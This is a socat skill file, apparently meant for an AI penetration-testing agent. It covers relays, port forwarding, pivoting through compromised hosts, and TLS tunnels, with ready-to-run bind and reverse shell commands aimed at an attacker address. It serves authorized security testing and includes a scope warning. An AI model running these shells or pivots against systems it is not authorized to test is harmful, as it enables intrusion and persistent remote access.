---
name: socat
description: Use this skill whenever a task involves relaying or forwarding network traffic, setting up a listener, building a bind or reverse shell, port forwarding / pivoting through a compromised host, creating an encrypted (TLS/SSL) tunnel, upgrading a dumb shell to a fully interactive TTY, connecting two sockets/files/programs, proxying through SOCKS/HTTP, or any use of socat. Trigger on phrases like "set up a listener", "forward this port", "relay traffic", "encrypted reverse shell", "pivot through", "tunnel to", "upgrade my shell to a pty", "netcat but with TLS", "expose this internal service", or any mention of socat directly — even if the user doesn't name socat, when the task is bidirectional data relaying, port forwarding, tunneling, or shell handling.
---

# Socat

## What It Is

Socat (SOcket CAT) is a multipurpose bidirectional relay that opens two "addresses" — TCP/UDP sockets, files, pipes, PTYs, programs, TLS endpoints, SOCKS/HTTP proxies — and streams data between them. It is "netcat on steroids": it does everything nc does plus SSL, IPv6, forking listeners, PTY allocation, and arbitrary stream chaining.

**Check installed:** `socat -V` (or `which socat`)
**No root required** for high ports. Root/sudo needed to bind privileged ports (<1024), allocate some PTYs, or raw interfaces. Itself sends no probes — it relays whatever you connect.

---

## How It Works

1. **Two addresses** — every invocation is `socat <address1> <address2>`. Socat connects/opens both, then pumps bytes both directions until one side closes.
2. **Address = type + params + options** — e.g. `TCP-LISTEN:4444,reuseaddr,fork`. The type sets the transport; comma-separated options tune it (`fork`, `reuseaddr`, `pty`, `ssl`, `cert=`).
3. **Listeners vs connectors** — `*-LISTEN` waits for an inbound connection; the plain `TCP:host:port` form dials out.
4. **fork** — on a `-LISTEN` address, keeps the listener alive and forks a child per client (otherwise socat exits after one connection).
5. **Chaining** — pairing two addresses (e.g. `TCP-LISTEN:8080,fork TCP:10.0.0.5:80`) turns socat into a relay/port-forwarder/tunnel.

**Default behavior** (`socat <a1> <a2>`): bidirectional relay, exits when either side closes, **single connection** unless `fork` is given. No encryption unless an `OPENSSL*` address or `ssl` option is used.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `socat [global-opts] <address1> <address2>`. Quote addresses with shell-special chars.
- **Privileges:** root only for ports <1024 / raw devices; otherwise any user.
- **Long-lived by nature:** listeners and tunnels run until killed or the peer closes. **Do not** wrap a listener in a short subprocess timeout — start it in the background (or with `run_in_background`) and tear it down explicitly. Use `fork` so it survives the first client.
- **Timeouts:** a one-shot connector returns when the peer closes. Tune idle/connect behavior with `-t<sec>` (linger after EOF) and `-T<sec>` (inactivity timeout) rather than an external kill.
- **Exit codes:** `0` = clean close of both streams; non-zero = bind/connect/permission failure or TLS error. "Address already in use" (without `reuseaddr`) and "Connection refused" are the common failures.
- **Nothing-found vs failure:** socat doesn't "find" anything — it relays. A listener with no inbound connection is working-but-idle, not failed. A failure is an error on stderr (bind denied, port in use, cert missing, host unreachable).
- **Cleanup:** kill the socat process when done; release the listening port; remove any cert/key files you generated; on a compromised host, remove forwarders you planted.
- **Debugging:** add `-d -d` (more `-d` = more verbose) and `-v`/`-x` to dump/hex-dump relayed data while troubleshooting a tunnel.
- **Chain with:** nmap/Metasploit through a forwarder to reach internal hosts; pair with a reverse shell to upgrade it to a full PTY; tunnel one tool's traffic over TLS via an `OPENSSL` pair.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Listen and give a shell (bind shell) | `socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash` |
| Catch a reverse shell (your listener) | `socat -d -d TCP-LISTEN:4444,reuseaddr -` |
| Send a reverse shell (on victim) | `socat TCP:<attacker>:4444 EXEC:/bin/bash` |
| Fully interactive reverse-shell catcher (PTY) | `socat file:$(tty),raw,echo=0 TCP-LISTEN:4444` |
| Local port forward / relay | `socat TCP-LISTEN:8080,reuseaddr,fork TCP:10.0.0.5:80` |
| Encrypted bind shell (TLS) | `socat OPENSSL-LISTEN:443,reuseaddr,fork,cert=server.pem,verify=0 EXEC:/bin/bash` |
| Connect to a TLS service | `socat - OPENSSL:host:443,verify=0` |
| nc-style connect (stdin/stdout to host) | `socat - TCP:target:22` |
| UDP relay | `socat UDP-LISTEN:53,reuseaddr,fork UDP:8.8.8.8:53` |
| Tunnel through an HTTP CONNECT proxy | `socat - PROXY:proxyhost:target:443,proxyport=3128` |
| Tunnel through a SOCKS4 proxy | `socat - SOCKS4:socks-host:target:80` |
| Bridge two serial/PTY ends | `socat -d -d PTY,raw,echo=0 PTY,raw,echo=0` |

---

## Common Address Types

| Address | Meaning |
|---------|---------|
| `TCP-LISTEN:<port>` | Listen for inbound TCP (`TCP4-LISTEN`/`TCP6-LISTEN` to force family) |
| `TCP:<host>:<port>` | Connect outbound over TCP |
| `UDP-LISTEN:<port>` / `UDP:<host>:<port>` | UDP listener / connector |
| `OPENSSL-LISTEN:<port>` / `OPENSSL:<host>:<port>` | TLS listener / connector |
| `EXEC:<cmd>` | Run a program, attach its stdin/stdout to the other address |
| `SYSTEM:<cmd>` | Like EXEC but runs via the shell (allows pipes/redirection) |
| `-` / `STDIO` / `STDIN` / `STDOUT` | Standard streams (nc-style use) |
| `PTY` | Allocate a pseudo-terminal (for interactive shells) |
| `FILE:<path>` / `OPEN:<path>` | Read/write a file or device |
| `UNIX-LISTEN:<path>` / `UNIX-CONNECT:<path>` | Unix-domain socket |
| `PROXY:<proxy>:<host>:<port>` | Tunnel via an HTTP CONNECT proxy (`,proxyport=`) |
| `SOCKS4:<proxy>:<host>:<port>` | Tunnel via a SOCKS4 proxy |

---

## Common Address Options

Appended comma-separated to an address (e.g. `TCP-LISTEN:443,reuseaddr,fork`).

| Option | Effect |
|--------|--------|
| `fork` | Fork a child per connection — keep the listener alive for many clients |
| `reuseaddr` | Allow immediate rebind to a port (avoid "Address already in use") |
| `bind=<ip>` | Bind the local socket to a specific interface/IP |
| `pty` | Allocate a PTY (use with `EXEC` for a saner interactive shell) |
| `stderr` | Merge the executed program's stderr into the stream |
| `setsid` | Run the program in a new session (detach controlling TTY) |
| `raw,echo=0` | Raw terminal, no local echo — for clean interactive TTYs |
| `cert=<file>` | TLS certificate (PEM) for `OPENSSL*` addresses |
| `key=<file>` | Separate private key file |
| `verify=0` | Disable peer-certificate verification (self-signed / no CA) |
| `cafile=<file>` | CA bundle to verify the peer against |
| `crlf` | Translate line endings to CRLF |

---

## Global Flags

| Flag | Effect |
|------|--------|
| `-d` (repeat `-d -d -d -d`) | Increase diagnostic verbosity (fatal → notice → info → debug) |
| `-v` | Print transferred data to stderr (text) |
| `-x` | Print transferred data as hex |
| `-lf <file>` | Log to a file |
| `-ly` | Log to syslog |
| `-t <sec>` | Linger this long after one stream hits EOF before closing the other |
| `-T <sec>` | Total inactivity timeout — close if idle this long |
| `-u` / `-U` | Unidirectional (left→right / right→left only) |
| `-b <n>` | Data-transfer block size |
| `-V` | Print version and feature list |
| `-h` / `-?` | Help |

> Confirm any unfamiliar address type or option with `socat -h` / the socat(1) man page on the installed build.

---

## Upgrading a Dumb Shell to a Full PTY

A common post-exploitation use — turn a raw reverse shell into a fully interactive TTY (job control, tab-completion, `vi`):

```bash
# On the attacker box — listen with a real terminal attached:
socat file:$(tty),raw,echo=0 TCP-LISTEN:4444

# On the victim — connect back handing over an interactive bash via PTY:
socat TCP:<attacker>:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

---

## Common Commands

```bash
# Bind shell: listen and serve /bin/bash to whoever connects
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash

# Reverse shell — victim dials back to your listener
socat TCP:10.10.14.5:4444 EXEC:/bin/bash          # on victim
socat -d -d TCP-LISTEN:4444,reuseaddr -            # on attacker

# Local port forward: expose internal 10.0.0.5:80 on your 8080
socat TCP-LISTEN:8080,reuseaddr,fork TCP:10.0.0.5:80

# Pivot: relay attacker traffic through a foothold to an internal host
socat TCP-LISTEN:3389,reuseaddr,fork TCP:172.16.0.10:3389

# Encrypted bind shell over TLS (generate a cert first)
openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 30 -out cert.pem
cat key.pem cert.pem > server.pem
socat OPENSSL-LISTEN:443,reuseaddr,fork,cert=server.pem,verify=0 EXEC:/bin/bash

# Connect to a TLS service and talk to it interactively
socat - OPENSSL:target:443,verify=0

# UDP relay (e.g. forward DNS)
socat UDP-LISTEN:53,reuseaddr,fork UDP:8.8.8.8:53

# nc-style: pipe stdin/stdout to a TCP port
socat - TCP:target:22

# Tunnel through an HTTP CONNECT proxy
socat - PROXY:proxy.corp:internal-host:443,proxyport=8080

# Debug a flaky tunnel (verbose + data dump)
socat -d -d -v TCP-LISTEN:9000,reuseaddr,fork TCP:10.0.0.5:9000
```

---

## Caveats

- **Authorization / scope.** Bind/reverse shells, pivots, and forwarders that reach into a network are post-exploitation actions — only run them against systems you are authorized to test. Relaying traffic into segments out of scope is a breach of engagement rules.
- **`verify=0` disables TLS authentication.** It encrypts but does not verify the peer — fine for opportunistic confidentiality, not for trust; never assume the far end is who you expect.
- **Forget `fork` and the listener dies after one client.** Add `reuseaddr,fork` to listeners you expect to reuse; without `reuseaddr` a quick restart hits "Address already in use".
- **EXEC/SYSTEM run real commands.** `EXEC:/bin/bash` on a `-LISTEN` is an unauthenticated remote shell to anyone who connects — bind to a specific interface and tear it down promptly.
- **Persistent processes.** Listeners and tunnels stay up until killed; the agent must explicitly stop them and free ports — they will not exit on their own.
- **Detectability.** Open listeners, odd outbound connections, and long-lived relays are exactly what host/network monitoring flags.
